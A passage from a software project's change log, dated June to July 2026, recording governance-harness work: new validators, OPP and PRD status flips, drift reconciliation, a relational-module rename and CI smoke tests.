enumeration-drift bullets, now added to `operating-principles.md §3`. It is backed by two
independent observations, the 10-of-53 OPP-status reconciliation (PR #177), and — fittingly — the
`SUMMARY.md` nav lag fixed in this very change, which is itself another instance of the law. The
principle names `validate-status-parity.sh` (OPP-0054) as the status instance and notes the
stronger design move: remove the mirror (link an index page) rather than re-listing every record.

No companion rule fires (SUMMARY.md and operating-principles.md are neither distillation triggers
nor audit-trail destinations); this change-log entry records the doctrine promotion as a material
direction change per §2 review discipline. The remaining learnings stay as observations; an
optional §10 "presence vs. shape" sharpening was identified and deferred to maintainer review.

## 2026-07-16 — File OPP-0054: status-parity validator (design-only) + fix a second drifted surface

Filed **OPP-0054 — Status-Parity Validator** (design-only per § 9; no validator code, no count
change). It proposes an always-on `validate-status-parity.sh` that recomputes each OPP record's
`Status` and asserts every *derived* surface agrees — the status-parity sibling of
`validate-catalog-counts.sh` (which recomputes counts) and the row-status completion of
`validate-list-completeness.sh` (which checks only that a row exists, never its status).

**Why now — the drift class bit twice this session.** PR #174 omitted a status flip → forced the
PR #177 closeout; PR #177 then reconciled 10 `candidates.md` annotations by hand but **silently
left a second surface drifted**: `docs/README.md`'s OPP-0012 row still read `proposed` while the
record read `accepted`. Scoping OPP-0054 required enumerating the mirror surfaces and surfaced that
miss
— now fixed in this same PR (line 132, `proposed → accepted`). The enumeration also established
that OPP status lives in **three** files easily confused by name: `candidates.md` (annotation),
`docs/README.md` (status column), and `docs/opportunities/README.md` (write policy, no status) —
and that two of my own prior observations each half-described a different one and mutually
"corrected" into error. The distillation entry supersedes both per the append-only convention.

**Root cause is structural** (ADR-0012 exempts `candidates.md` from the companion-rule floor as
*organizational*), so the fix is a validator, not more discipline. Recommended promotion path is a
short PRD, because two § 10 forks are genuinely unresolved (missing-annotation policy; BLOCK vs.
WARN posture). Satisfiers: `shared-observations.md` entry (PRD-0004 distillation, fired by the new
OPP) + this change-log entry (audit trail).

## 2026-07-15 — Reconcile the OPP candidates index against record status (10 entries)

Closing out OPP-0053 exposed that `docs/opportunities/candidates.md` had drifted from the
canonical `Status` field of the records it indexes. A full reconciliation of all 53 OPP records
against their index annotations found **10 disagreements** — OPP-0012 / 0025 / 0027 / 0028 /
0029 / 0030 / 0031 / 0032 / 0051 / 0053 all annotated `proposed` or `exploring` while their
records read `accepted`, some for over six weeks, carrying stale sub-claims (`PRD-0014 in
flight`, `PRD-0013 in flight`). All ten realigned to each record's canonical status, with the
acceptance date taken from the record's own `Last Updated` field (the authoritative statement of
when the disposition was made) rather than the merge-commit date.

**Root cause is structural, not clerical.** ADR-0012 split this directory deliberately:
`README.md` is *structural* and ADR-gated, `candidates.md` is *organizational* and explicitly
exempt from the companion-rule floor so clusters can be regrouped freely. That exemption is why
the index is cheap to edit — and why nothing reconciles it back. It is the same failure
`validate-catalog-counts.sh` mechanizes away for counts, with no equivalent gate for status. The
drift clusters where work moves fastest (the entire frontier-agent cluster, OPP-0027..0031,
shipped without a single index annotation following), so the index was least accurate exactly
where a reader most needed it. A status-parity validator — recompute-and-compare, the natural
sibling of catalog-counts — is recorded in `shared-observations.md` as an OPP candidate rather
than actioned here; this change reconciles the current state and does not mechanize it.

Also updated **OPP-0053's own record**, whose `Status` still read that Layer 2 "remains a
deferred follow-on PRD" after Layer 2 shipped in PR #176: status now records end-to-end delivery
across PRD-0034 + PRD-0035, with an appended dated Disposition entry (the prior `Proposed
(2026-07-10)` block preserved per the append-only convention) and the `Last Updated` ledger
carrying its `Prior:` chain.

## 2026-07-13 — Implement PRD-0035: ambient auto-capture stub (OPP-0053 Layer 2, delivered)

Implemented PRD-0035 by upgrading the `distillation-prompt.sh` Stop-hook (sample-project
reference implementation) from *remind* to *scaffold*: on its existing fire condition it now
emits an ADR-0002-shaped **inert stub** (six fields; `Context` and the `Contributed by` date
pre-filled from the git context it already computes; judgement fields as bracketed fill-tokens)
and — Option B — persists a copy to a gitignored `.claude/drafts/` file (best-effort;
degrades to stdout-only if `.claude/` is unwritable, preserving exit-0-always). Root `.gitignore`
re-ignores `platform/examples/sample-projects/*/.claude/drafts/` (the reference `.claude/**` is
otherwise negated-to-tracked); real consumers rely on the standard global `.claude/` ignore.

**Inertness verified**: the emitted stub fails `validate-observation-hygiene.sh --scan-file`
(its placeholder `Confidence`/`Severity` are non-enum) and carries strict-uppercase bracketed
tokens that `validate-placeholders.sh` flags — it cannot merge or masquerade as a real
observation. All the
silent-exit paths (satisfier present, no trigger, on base) are unchanged. New
`TestDistillationPromptHook` (4 hermetic git-fixture cases: scaffold-on-trigger, silent×2,
inertness). Docs updated: `stigmergy.md` §4 point 2 (remind→scaffold), `cycle-end-distillation.md`,
`platform/agents/claude-code/README.md`. No validator-count change (stays 25); the hook file is
under the `platform/**` `.placeholder-ignore` exemption, so its literal template tokens are not
flagged. **OPP-0053 is now delivered end-to-end** — Layer 1 (enforcement) + Layer 2 (ergonomics).

## 2026-07-13 — Accept PRD-0035: Ambient Auto-Capture (OPP-0053 Layer 2, design-only)

Accepted **PRD-0035 (design-only per § 9)** — ratifies OPP-0053's **Layer 2**, the deferred
ambient auto-capture half. Rather than a new hook, it **upgrades the existing
`distillation-prompt.sh` Stop-hook** (reference implementation) from *remind* to *scaffold*: on
its existing fire condition (a distillation-trigger path changed on the branch, no satisfier
touched), it also emits an **ADR-0002-shaped inert stub** — six fields, `Context` and the
`Contributed by` date pre-filled from git context, judgement fields left as fill-points. Layer 1
(PRD-0034) is the enforcement half; this is the **ergonomics half** — same schema, pre-poured so
conforming is the default.

The stub is **inert by construction**: its `Confidence`/`Severity` placeholders are non-enum
values, so `validate-observation-hygiene.sh` (Layer 1) rejects an unfilled stub — the robust
guarantee — and strict-uppercase `[[…]]` tokens additionally trip `validate-placeholders.sh`.
The scaffold can never satisfy the very check it stands in for. The one reviewable **§10-adjacent
design fork** is the stub destination: **Option B (recommended)** — write to a gitignored
`.claude/drafts/` file + prompt pointer — vs. Option A (stdout only) vs. rejected Option C (append
to the governed ledger). Ergonomics-only: no claim moves Enforced/Asserted, no validator-count
change (stays 25), no schema change. On implementation-merge, **OPP-0053 is delivered end-to-end**
(enforcement + ergonomics). PRD-index row added to `docs/README.md`.

## 2026-07-12 — Close out OPP-0053: flip `proposed → accepted` (Layer 1 shipped)

Flipped **OPP-0053 → accepted** (body status + parenthetical + `docs/README.md` index row) now
that Layer 1 (`validate-observation-hygiene.sh`, PR #173) is on `main`. This flip should have
ridden on the implementing PR (the OPP-0012 precedent); it did not, so this is a standalone
closeout. Layer 2 (the ambient auto-capture Stop-hook) remains a deferred follow-on PRD, so the
`accepted` status reflects the PRD-0034 acceptance bar (Layer 1 merge), not full two-layer
delivery. Paired distillation observation captures the process lesson — status flips belong in
the implementing PR, and the README status column drifts independently of the OPP-body status.

## 2026-07-11 — Implement PRD-0034: ship `validate-observation-hygiene.sh` (OPP-0053 Layer 1)

Implemented the ratified PRD-0034 (and flips **OPP-0053 → accepted** at merge). Shipped
`platform/validators/validate-observation-hygiene.sh` — the knowledge-ledger instance of the
**structured-agent-ledger gate**: a diff-based linter (Bash 3.2 + inline Ruby, 3-state exit,
`--scan-file` seam) that lints each observation whose `###` heading was **added** vs. the base
branch against the ADR-0002 shape (six fields; `Confidence` ∈ {low, medium, high}; `Severity` ∈
{informational, governance-relevant, architectural, risk-bearing}, **enforce-as-locked**;
`Contributed by` name + ISO date). Enum checks normalize case and tolerate trailing prose;
history is grandfathered (only diff-added records are linted). Registered under
`management/knowledge-capture` (v1.2.0 → **1.3.0**) — an **active** module, so the harness runs
this **live/dogfood**, unlike the predict-clean content validators.

Propagation (validator count **24 → 25**): CI step (`harness.yml`), `AGENTS.md` run-order,
`kernel/base/module.yaml` catalog, `harness-governance` SKILL chain + signature note,
`platform/validators/README.md` (table + run-list + test-list + counts), root `README.md`
(table + mermaid + word-form count), `SUMMARY.md`, `how-to-read.md`, `diagrams.md`,
`cover-back.svg`, and `VALIDATOR_SCRIPTS` + a new `TestValidateObservationHygiene` case (6
scan-file fixtures + hermetic git-fixture grandfather/new-off-enum proofs + module-inactive +
usage-error coverage). `docs/architecture/stigmergy.md` §4 names the structured-agent-ledger
gate species and cross-references the verdict-ledger sibling `validate-coordination-verdicts.sh`
(OPP-0052) — the convention-layer reconciliation. Paired distillation observation captures the
self-referential dogfood-loop property. Layer 2 (the ambient auto-capture Stop-hook) remains a
deferred follow-on PRD.

## 2026-07-11 — Accept PRD-0034: Observation-Hygiene Content Validator (`validate-observation-hygiene.sh`)

Accepted **PRD-0034 (design-only per § 9)** — ratifies **Layer 1** of OPP-0053 and flips it
`proposed → exploring`. Ships `validate-observation-hygiene.sh`, a diff-based content validator
that lints each observation *added vs. base* in `docs/knowledge/shared-observations.md` against
the ADR-0002 six-field shape (both enums + ISO date), grandfathering the existing 105. Unlike the
requirement-set content validators, `knowledge-capture` is **active on the harness**, so this one
runs **live/dogfood** (not predict-clean) — every new harness observation must conform.

The load-bearing decision, resolved in the § 10 claim table: **`Severity` enforce-as-locked**.
Off-enum values (`process`, `low`/`medium` misfiled from `Confidence`, `architecture`,
`programming-discipline`, `security`) fail on new observations. Rationale sharpened during
authoring: ADR-0002 makes `Severity` drive the escalation table (`governance-relevant → revision
tracker`, `architectural → ADR`, `risk-bearing → risk register`), so the 59% off-enum drift
silently defeats severity-driven escalation — the drift is the defect, not the schema. The
rejected alternative (amend ADR-0002 to admit `process`) is ADR-domain and left to a future ADR.

Also ratifies the **convention-layer reconciliation with OPP-0052**: `stigmergy.md` § 4 names the
*structured-agent-ledger gate* species so this validator and `validate-coordination-verdicts.sh`
read as two instances of one contract (separate module homes, no shared code). Layer 2 (the
ambient auto-capture Stop-hook) is deferred to its own follow-on PRD. Implementation bumps the
validator count 24 → 25. PRD-index row added to `docs/README.md`.

## 2026-07-10 — File OPP-0053: Observation-Ledger Hygiene Gate (knowledge-ledger enforcement half)

Filed **OPP-0053 (proposed)** — the **sibling** of OPP-0052, reconciled as the same
*structured-agent-ledger gate* species retargeted from the verdict ledger to the knowledge ledger
(`docs/knowledge/shared-observations.md`). `management/knowledge-capture` enforces that an
observation *exists* and *connects* (audit-trail + distillation pointers) but never checks its
ADR-0002 *shape*; the schema drifted for want of a validator — of 105 live observations, **62
(59%) carry an off-enum `Severity`**, the most-severe canonical level `risk-bearing` is used
**0×**, and ~20% omit `Confidence` or `Contributed by`.

Proposes two layers: (1) `validate-observation-hygiene.sh` — a diff-based BLOCK linter checking
each *added* observation against ADR-0002 (six fields, `Confidence`/`Severity` enums, ISO date),
module-gated with predict-clean, grandfathering the existing 105; (2) an ambient auto-capture
Stop-hook that scaffolds a schema-shaped **inert stub** when a session touched a
distillation-trigger path but not the ledger — the active-trace half `stigmergy.md` §4 half-draws.
Reconciliation with OPP-0052 lands at the **convention layer, not shared code** (name the species
in `stigmergy.md`; separate module homes), since a Markdown field-parser and a JSON
schema-validator barely overlap. The `Severity` **enforce-as-locked vs. amend-ADR-0002** call is
the one load-bearing PRD-time (§ 10) decision — current lean: enforce-as-locked (drift is the
defect, not the schema). Layer 1 takes the validator count 24 → 25. Status `proposed` pending a
PRD that ships Layer 1 + the species-naming first, Layer 2 as a follow-on. Paired distillation
observation captures the presence-vs-shape enforcement gap. Index rows added to `docs/README.md`
and `docs/opportunities/candidates.md`.

## 2026-07-09 — File OPP-0052: Federated Review-Lane Contract (review-lane enforcement half)

Filed **OPP-0052 (proposed)** — the **review-lane** complement to OPP-0046 / PRD-0025's
scope-lane. Where the scope-lane mechanized *who writes what* (`work-package` lane contract +
`validate-lane-integrity.sh`), the review-lane mechanizes *who reviews whom, in what artifact,
and how verdicts are tallied*: a `platform/templates/coordination/` scaffold, a provider-neutral
verdict schema `{ taskId, reviewer, verdict, severity, findings[], timestamp }`, and a
`validate-coordination-verdicts.sh` linter so cross-provider reviewers (Claude / Codex / Copilot
/ Antigravity) emit one tally-able artifact an adjudicating core can score mechanically.

Harvested from a consumer federated-review field cycle (Workflow #24, `upstream-harvesting.md`):
field-proven before authored — the two Enforced rules (canonical shared `taskId` binding; the
decorrelated-coverage check) each fix a specific observed defect (verdict label-swap;
core-only adjudication), with decorrelated-provider *routing* asserted via the onboarding skill. The enforcement half of a two-layer inter-agent contract whose design
authority-of-record lives in a consumer supervisor's ADR; the harness half is what lets every
governed repo inherit the substrate rather than re-derive it. Status `proposed` pending a PRD
that ships the schema + validator wedge with a § 10 claim classification. Paired distillation
observation captures the consumer-authority / harness-enforcement stratification. Index rows
added to `docs/README.md` and `docs/opportunities/candidates.md`.

## 2026-07-09 — Implement PRD-0033: rename `data/relational-postgres` → `data/relational-sql` (engine-in-artifact)

Executed the ratified PRD-0033 (and flipped **OPP-0012 → accepted**): `git mv` the relational
data module to `data/relational-sql`, `id`/`version` → `relational-sql` / `2.0.0`, with every
other module field (dependsOn, requiredArtifacts, sensitivePaths, the migration-touch companion
rule, reviewGates) carried through verbatim. Added an `engine:` enum
(`postgres`/`mysql`/`mariadb`/`sqlite`, single-value) to the `migration-readiness.md` template —
declared in YAML frontmatter and mirrored by a "Database Engine" section with engine-conditional
dialect/tooling guidance and a SQLite embedded-posture note (Asserted-only in v1; no validator).

Atomically migrated every in-repo consumer in the same commit — the 4 compositions
(`node-web-saas-postgres`, `python-api-service-postgres`, `brownfield-lite`,
`web3-risk-analytics`), `domains/supabase`'s `dependsOn`, and the 2 sample-project manifests —
and swept the live-catalog prose (architecture/module READMEs, workflow guides, templates, the
onboarding skill, `module-types.md`, and top-level README/SUMMARY nav). Historical records (prior
change-log entries, OPP/PRD bodies, `candidates.md`/`roadmap.md` scope rows, dated plans/specs)
were left as written. Profile-module count is **unchanged at 52** (a rename, not an addition).

Fires the PRD-0004 distillation rule (module manifest + OPP edits), satisfied by the paired
`shared-observations.md` entry on in-repo-blast-radius / atomic-cutover-vs-alias economics; this
change-log entry also satisfies the knowledge-capture audit-trail rule for that observation.

## 2026-07-09 — Capture three validator-ergonomics observations (consumer-scrubbed)

Recorded three field observations in `docs/knowledge/shared-observations.md`, contributed by
an Antigravity (Gemini) agent during consumer-project validation runs: (1) `file:///` /
`vscode://` / `cursor://` links break `validate-doc-references.sh` protocol filtering;
(2) sibling git worktrees leave submodule (`.harness/`) dirs empty, so doc-reference checks
fail there; (3) `validate-skill-content.sh` false-positives on legitimate security-training
content describing prompt-injection vectors. Consumer identifiers were generalized before
capture (removed a denylisted workspace name from the redaction-guarded file). This entry is
the audit-trail satisfier the `knowledge-capture` companion rule requires for any
shared-observations addition.

Authored and launched the **Upstream Harvesting Guide** (`platform/workflow/upstream-harvesting.md`) as Workflow #24, establishing the intake, refactoring, and integration protocol for harvesting customized consumer modules back into the core platform repository.

Additionally:

- Patched the diagram list in `HARNESS.md` to include Diagram #16 (`Work-Package Lane Contract`), satisfying the entrypoint companion rule.
- Bumped the workflow count (from 23 to 24) across `SUMMARY.md`, `platform/reference/how-to-read.md`, `docs/architecture/diagrams.md`, and `docs/_assets/cover-back.svg`.
- Added the `docs/architecture/stigmergy.md` concept page.
- Hardened integration tests (`test_validators_integration.rb`) by disabling `gpgsign` in temporary git fixtures so mock-commit setup no longer depends on the operator's global signing config.

This change touches the `HARNESS.md` governance entrypoint, firing the kernel/base
governance-entrypoint companion rule (`validate-companions.sh`); it is satisfied by this
change-log entry, which the rule's `humanReview` guidance permits for routine
documentation-consistency maintenance (a diagram-list catch-up to the already-existing
Diagram #16, not a new governance decision). No PRD-0004 distillation trigger fires — the
change touches no OPP, ADR, module manifest, or the active-module catalog.

## 2026-07-02 — PRD-0033 ratifies the relational-module generalization (design-only, § 9)

Authored **PRD-0033** promoting **OPP-0012** — generalize `data/relational-postgres` →
engine-agnostic `data/relational-sql`, with the SQL engine declared as an enum
(`postgres`/`mysql`/`mariadb`/`sqlite`) **in the artifact** (`migration-readiness.md`), not
`module.yaml`. This is the design pass only; a separate implementing PR performs the rename.

The PRD resolves OPP-0012's five open questions against disk-verified facts gathered
2026-07-02: (1) **migration approach — hard, atomic, single-commit rename**, no alias facility,
because the rename's entire blast radius is in-repo (4 compositions + `domains/supabase`'s
`dependsOn` + 2 sample manifests + ~30 prose refs) and OpenEMR — the motivating consumer —
declares no data module, so no external manifest depends on the old id; (2) **engine lives in
the artifact** (the `module.schema.json` `additionalProperties: false` constraint forbids it
on `module.yaml`, same as the PRD-0028 foundries enum); (3) **single-value** engine; (4) keep
**SQLite in the shared module** for v1, factor out `relational-embedded` only if footnotes
overwhelm; (5) **`relational-sql` first**, then OPP-0009's `embedded-key-value`.

Design-only per § 9 — this PR touches no `module.yaml`/OPP/ADR, so it does not fire the
PRD-0004 distillation rule; the paired observation (rename economics when blast radius is
100% in-repo) is captured in the implementing PR, at the `module.yaml` + OPP-0012 status edit
that triggers the rule. OPP-0012 stays `proposed` until that implementing merge.

## 2026-06-30 — Scheduled doc-watch entry accepted + count corrected (automation recipe drift)

The scheduled Monday doc-watch automation fired **twice** during this session (a
2026-06-29 entry for the 06-28→29 window, and a 2026-06-30 entry for the 06-29→30 window),
each appending an "ALL CLEAR" cadence entry to `docs/doc-watch-log.md`. Both were
substantively correct and verified against disk — **except, in both, one count**: each
reported `templates 104`, a non-canonical figure that counts every `.md` under
`platform/templates/` *including* the per-subdir `README.md` files. The canonical recipe
(`validate-catalog-counts.sh`: `find … -name '*.md' ! -name 'README.md'`) is **98**.
Corrected both inline with transparent correction notes.

**Flag for the maintainer (root cause):** this is the same error on two consecutive
auto-runs, so the scheduled doc-watch routine's template-count recipe is systematically
non-canonical and will reintroduce the drift on every future run. The automation is an
external scheduled agent (no in-repo script, no session cron, no `.claude/scheduled_tasks.json`),
so it can't be fixed from a working session — its prompt/recipe should be aligned with
`validate-catalog-counts.sh` at the source. Fittingly, the doc-watch log keeps catching
drift in its own auto-generated entries. No other change.

## 2026-06-30 — Backlog-hygiene reconciliation: OPP-0027 closed, OPP-0047 cross-linked

Cleaned up the two stale-status loose ends the 3-lens triage surfaced after the cluster wave:

- **OPP-0027** (frontier-agent posture, cluster anchor): flipped `proposed` → `accepted`.
  The posture is fully realized through its four satellites (`agent-observability`,
  `ai-foundry-target`, `intelligent-model-routing`, `agent-defense-in-depth` + the OPP-0051
  v2 enforcement). The `management/frontier-agent-posture` umbrella overlay it also proposed
  was **deliberately not built** — per the OPP's own Open Question 1 (incremental à-la-carte
  adoption over a forced umbrella), which is what shipped; an umbrella would add a forcing
  dependency with no capability the satellites lack. Disposition + Promotion filled to record
  what shipped vs. what was dropped.
- **OPP-0047** (delivery-cost & unit-economics): stays `proposed` (the wedge is unbuilt), but
  its Last-Updated + Disposition now cross-link **PRD-0025**, which formally adopted it as a
  deferred v2 phase of `management/work-package`. Tracked-but-deferred inside an accepted PRD,
  no longer free-floating.

`docs/README.md` OPP index updated for OPP-0027. One paired distillation observation
(anchor-OPP disposition — "accepted" when satellites ship, with the umbrella dropped-as-
redundant explicitly dispositioned). No catalog-count or code change.

## 2026-06-28 — OPP-0025 shipped: consumer-side integration smoke test (new thread after the cluster closed)

With the frontier-agent cluster thread complete, a 3-lens backlog triage (value / readiness
/ staleness, three parallel agents over the 13 open OPPs) converged on **OPP-0025** as the
highest value×readiness item carrying no maintainer-strategic gate. Shipped it directly per
the half-day-fully-biased-OPP discipline (no PRD — all 7 open questions already carried
resolved biases).

Delivered a **`submodule-smoke-test` job** in both consumer CI templates
(`platform/templates/ci/{github-actions.yml,gitlab-ci.yml}`): a separate clean-checkout job
that asserts `.harness/` materialized (with an actionable failure message) and smoke-runs one
validator against the consumer's manifest — catching the two silent submodule-integration
failures (fresh clone without `--recurse-submodules`; pinned SHA unreachable upstream) that
the harness's own CI cannot see by construction. Added a § Submodule Smoke Test to the CI
template README and made `submodule-integration.md` § 6's recipe reference present-tense.
Additive — no validator, module, § 10 claim, or catalog-count change. **OPP-0025** flipped
`proposed` → `accepted`; its Q7 sibling (the intra-repo M-j gap) noted as already discharged
by `validate-list-completeness.sh`. One paired distillation observation (cross-repo
enforcement topology — the producer ships the check into the consumer's CI).

**Backlog hygiene surfaced by the triage (noted, not bundled here):** OPP-0027 (frontier-agent
posture anchor) is now a closeable loose end — its four satellites all shipped, only the thin
umbrella overlay was never built; and OPP-0047 (delivery-cost) wants a cross-link to PRD-0025
(which adopted it as a deferred v2 phase). Both are light maintainer-pass items.

## 2026-06-28 — doc-watch sweep: front-door drift fixed after the #150–#158 cluster wave (+ a real test-coverage gap)

Routine doc-watch after the nine-PR frontier-agent cluster wave (validators 20 → 24,
profile modules 49 → 52). Three parallel agents audited the front-door; findings verified
against disk. The validator-guarded surfaces (catalog-counts, list-completeness, the
`docs/README.md` indexes) stayed clean; drift was confined to the unguarded prose:

- Stale "18/20" validator counts in `platform/validators/README.md` (×2),
  `docs/architecture/diagrams.md`, and `docs/roadmap.md` → 24.
- `docs/roadmap.md` narrative still called the cluster's v2 enforcement a "future OPP" →
  corrected to record it shipped (OPP-0051), with only the code-cross-reference half deferred.
- `SUMMARY.md` GitBook nav (not the list-completeness-guarded index) was missing 7 PRD
  rows (0026–0032) and 4 OPP rows (0048–0051) → added.
- **Real coverage gap:** `test/test_validators_integration.rb`'s `VALIDATOR_SCRIPTS`
  (auto-generates the uniform `--help` coverage tests) was missing the four new
  validators → added (20 → 24; dynamic test count now 72, all green). Surfaced only
  because the watch cross-checked the prose "× 18 validators" against the actual list.

Recorded in `docs/doc-watch-log.md`. Deferred (logged): a pre-existing `HARNESS.md`
diagram-enumeration inconsistency (names 15, count says 16) — editing the entrypoint trips
the governance-companion rule, disproportionate for a one-item list fix.

## 2026-06-28 — PRD-0032 implementation: three cluster content validators shipped — artifact-content v2 enforcement complete (OPP-0051)

Implemented **PRD-0032** in one PR, shipping the three remaining artifact-content
validators of OPP-0051's family:

- `validate-foundry-target.sh` — `foundry-targets.md`: ≥1 foundry from the enum, each
  `live`/`roadmap`.
- `validate-model-routing.sh` — `model-routing.md`: ≥1 task→model route (providers
  free-form).
- `validate-agent-defense-in-depth.sh` — `agent-defense-in-depth.md`: all four pattern keys.

Each is a near-exact copy of the shipped `validate-trace-contract.sh` skeleton
(requirement-set activation gate, Bash 3.2 + Ruby `YAML.safe_load`, 3-state exit,
`--scan-file` seam, predict-clean) with the artifact path and a small invariant block
swapped, plus a machine-checkable YAML frontmatter block added to each template (real
example values so the template self-validates). 16 new fixture tests (203 total, 0
failures); shellcheck-clean.

**Validator count 21 → 24.** Full propagation across the CI workflow, AGENTS.md, the
harness-governance SKILL (chain + bullet), `validators/README` (3 table rows + run-list +
test-list), the `kernel/base` catalog, the root README (table + mermaid + word-form
counts), and SUMMARY. **PRD-0032** marked Accepted (implemented); **OPP-0051** updated to
record the family complete. One paired distillation observation (validator-family cost is
propagation, not logic — bundle to amortize).

**Cluster status:** the frontier-agent posture's **artifact-content v2 enforcement is now
complete across all four satellites** (trace-contract, foundry-target, model-routing,
defense-in-depth). The only remaining cluster work is the **code-cross-reference** half
(declarations match running code) + companion rules — still deferred, gated on consumer
code paths.

## 2026-06-28 — PRD-0032: cluster content validators, phases 2–4 design contract (OPP-0051, design-only)

Authored **PRD-0032**, ratifying the **three remaining** artifact-content validators of
OPP-0051's family (phase 1, `validate-trace-contract.sh`, shipped via PRD-0031):

- `validate-foundry-target.sh` — `foundry-targets.md`: ≥1 foundry from the enum, each with
  a `live`/`roadmap` status.
- `validate-model-routing.sh` — `model-routing.md`: ≥1 task→model route (providers
  free-form, no enum).
- `validate-agent-defense-in-depth.sh` — `agent-defense-in-depth.md`: all four pattern keys
  present.

Each mirrors the shipped `validate-trace-contract.sh` skeleton **exactly** — the
requirement-set activation gate, Bash 3.2 + Ruby `YAML.safe_load`, 3-state exit,
`--scan-file` seam, predict-clean — and adds a machine-checkable frontmatter block to its
template. The three are folded into **one** PRD rather than three near-copies because, per
§ 7, they are a single change-class (the artifact-content-shape pattern instantiated three
times); the PRD references the skeleton once and tabulates the per-instance invariants.
Implementation may land in one PR or staged; validator count 21 → 24 across the three. The
code-cross-reference half and companion rules stay deferred for all three.

Design-only per § 9 — validators + template frontmatter + propagation ship in the
implementing PR(s); no catalog-count change this PR. Propagation: `docs/README.md` PRD
index row; OPP-0051 updated with a PRD-0032 traceability note; one paired distillation
observation (one change-class = one PRD even for N instances). On completion of these
phases, the cluster's artifact-content v2 enforcement is fully built across all four
satellites.

## 2026-06-28 — PRD-0031 implementation: `validate-trace-contract.sh` shipped — the cluster's first v2-enforcement validator (OPP-0051 accepted)

Implemented **PRD-0031**, shipping the frontier-agent cluster's first **v2-enforcement**
validator: **`validate-trace-contract.sh`**, the artifact-content/shape check for
`docs/observability/trace-contract.md`. It mirrors `validate-sast-coverage.sh` — Bash 3.2 +
inline Ruby `YAML.safe_load`, 3-state exit, `--scan-file` fixture seam, module-gated /
predict-clean — and asserts three load-bearing invariants: `semconv_version` pinned, at
least one conventional GenAI span, and `content_capture ∈ {opt-in, none}`.

Two implementation notes worth recording: (1) the activation gate keys off the **artifact's
requirement-set** ("any active module requiring `trace-contract.md`") rather than a single
module id, because the artifact is *shared* — `agent-observability` owns it and
`ai-foundry-target` reuses it via the deferred-dependency model; (2) the **machine-checkable
YAML frontmatter** was added to the `trace-contract.md` template (line 1, before the
copyright comment, with real example values so the template self-validates) — the same shape
`sast-coverage.md` already uses.

Seven fixture tests (`TestValidateTraceContract`), shellcheck-clean, predict-clean on the
harness's own CI. Full propagation: the CI workflow step, AGENTS.md, the harness-governance
SKILL chain + detailed bullet, `platform/validators/README.md` (table + run-list + test-list),
the `kernel/base` validators catalog, the root README (table + mermaid box + word-form
counts), and SUMMARY (validator list + count) — **validator count 20 → 21** across every
`validate-catalog-counts` site. **OPP-0051** flipped `exploring` → `accepted`. The
code-cross-reference half + companion rule stay deferred; the foundry-target / model-routing /
defense-in-depth content validators are follow-on phases reusing this validator's
shape-assertion skeleton.

## 2026-06-28 — PRD-0031: trace-contract content validator design contract (OPP-0051 first deliverable, design-only)

Authored **PRD-0031**, ratifying OPP-0051's first concrete deliverable: **`validate-trace-contract.sh`**,
the artifact-content half's anchor validator. It mirrors the shipped `validate-sast-coverage.sh`
exactly — module-gated and predict-clean (no-op on the harness's own CI), parses a small
YAML frontmatter block on `docs/observability/trace-contract.md`, Bash 3.2 + inline Ruby
`YAML.safe_load`, 3-state exit, and a `--scan-file` fixture seam. It asserts three
load-bearing invariants (presence + shape only, never exhaustive correctness):
`semconv_version` pinned, at least one span in a conventional GenAI operation shape, and a
`content_capture` posture from `{opt-in, none}`.

Two design choices worth recording: (1) the **activation gate spans both modules that
require the artifact** — `agent-observability` (owns it) and `ai-foundry-target` (reuses it
via the deferred-dependency model) — so a consumer activating either gets the check; and
(2) the § 10 table **decomposes PRD-0014's single Half-enforced claim into two sub-axes** —
C-TRACE-1 (artifact-shape → now Enforced, buildable today) and C-TRACE-2
(runtime-conformance → stays Asserted, needs a consumer code path). The implementing PR adds
a frontmatter block to the trace-contract template and bumps the validator count 20 → 21.

Design-only per § 9 — the validator + template frontmatter + propagation ship in the
implementing PR (no catalog-count change this PR). Propagation: `docs/README.md` PRD index
row + OPP-0051 index flip (`proposed` → `exploring`); OPP-0051 flipped with a Last-Updated
note; one paired distillation observation (§ 10 sub-axis decomposition). OPP-0051 flips
`accepted` at the validator's implementation-merge; the foundry-target / model-routing /
defense-in-depth content validators are follow-on phases reusing the shape-assertion skeleton.

## 2026-06-28 — OPP-0051: opened the frontier-agent cluster v2-enforcement thread (design-only)

With the cluster fully built, filed **OPP-0051** to open the v2-enforcement thread each of
the four satellite PRDs (PRD-0014 / 0028 / 0029 / 0030) deferred. Rather than re-defer the
whole thing or over-commit to four validators + four companion rules, the OPP **splits
"enforcement" on the exact predicate that caused the v1 deferral:**

- **Artifact-content / shape conformance** (is the declared artifact internally
  well-formed?) — needs no consumer code, **fixture-testable today** like the shipped
  `validate-sast-coverage`. **Proposed to build**, anchored on `validate-trace-contract.sh`
  (OTel trace conformance is the cross-foundry anchor the other three lean on),
  module-gated / predict-clean; the other three content validators reuse its
  shape-assertion skeleton as follow-on phases.
- **Code-cross-reference** (does the declaration match the running code?) — still needs a
  consumer's fixed code path to anchor a companion rule, so it **stays deferred**.

The validators assert load-bearing invariants only (presence + shape — a version pin
exists, a span is declared in the conventional form), never exhaustive correctness,
mirroring `validate-module-stability`'s "presence + enum only." Propagation:
`docs/README.md` OPP index row, `docs/opportunities/candidates.md` entry, one paired
distillation observation. OPP-0051 is `proposed` — no PRD or implementation yet.

## 2026-06-28 — PRD-0030 implementation: `architectures/agent-defense-in-depth` shipped — the frontier-agent cluster is complete (OPP-0031 accepted)

Implemented the **fourth and final** frontier-agent-cluster satellite (anchor OPP-0027).
Shipped the opt-in **`architectures/agent-defense-in-depth`** module + `README.md` and
**two** templates in the existing `templates/security/` subdir (no new list-completeness
row): `agent-defense-in-depth.md` (a single artifact with four named sections, one per
Microsoft pattern — scope-containment, least-permissions, human-in-the-loop, agent
identity) and `append-only-action-log.md` (the operator-owned audit log substantiating
pattern #4).

The action log is **optional in the schema but required-by-convention via a review gate
when the project declares any autonomous (non-draft) action** — a conditional requirement
the `module.yaml` schema cannot express and the harness cannot observe, so it is encoded
as `optionalArtifacts` + a `reviewGates` entry (schema-permissive, human-enforced).
Composes with OPP-0022 (healthcare patient-facing safety as the domain instantiation) and
is orthogonal to the OPP-0006 trust-tier model; the pre-LLM transport gate is **named** as
a related-but-distinct future template. Like its siblings, **v1 is declarative — no
companion rule, no validator** (pattern-specific validators are the v2 follow-up).

Propagation: SUMMARY architectures list, root README module table + tree,
`templates/README.md` (two Security rows), `harness-onboarding` SKILL, and the
catalog-count prose sites (modules 51→52, all 60→61, templates 96→98). **OPP-0031**
flipped `exploring` → `accepted`; the roadmap now records the **cluster as fully built —
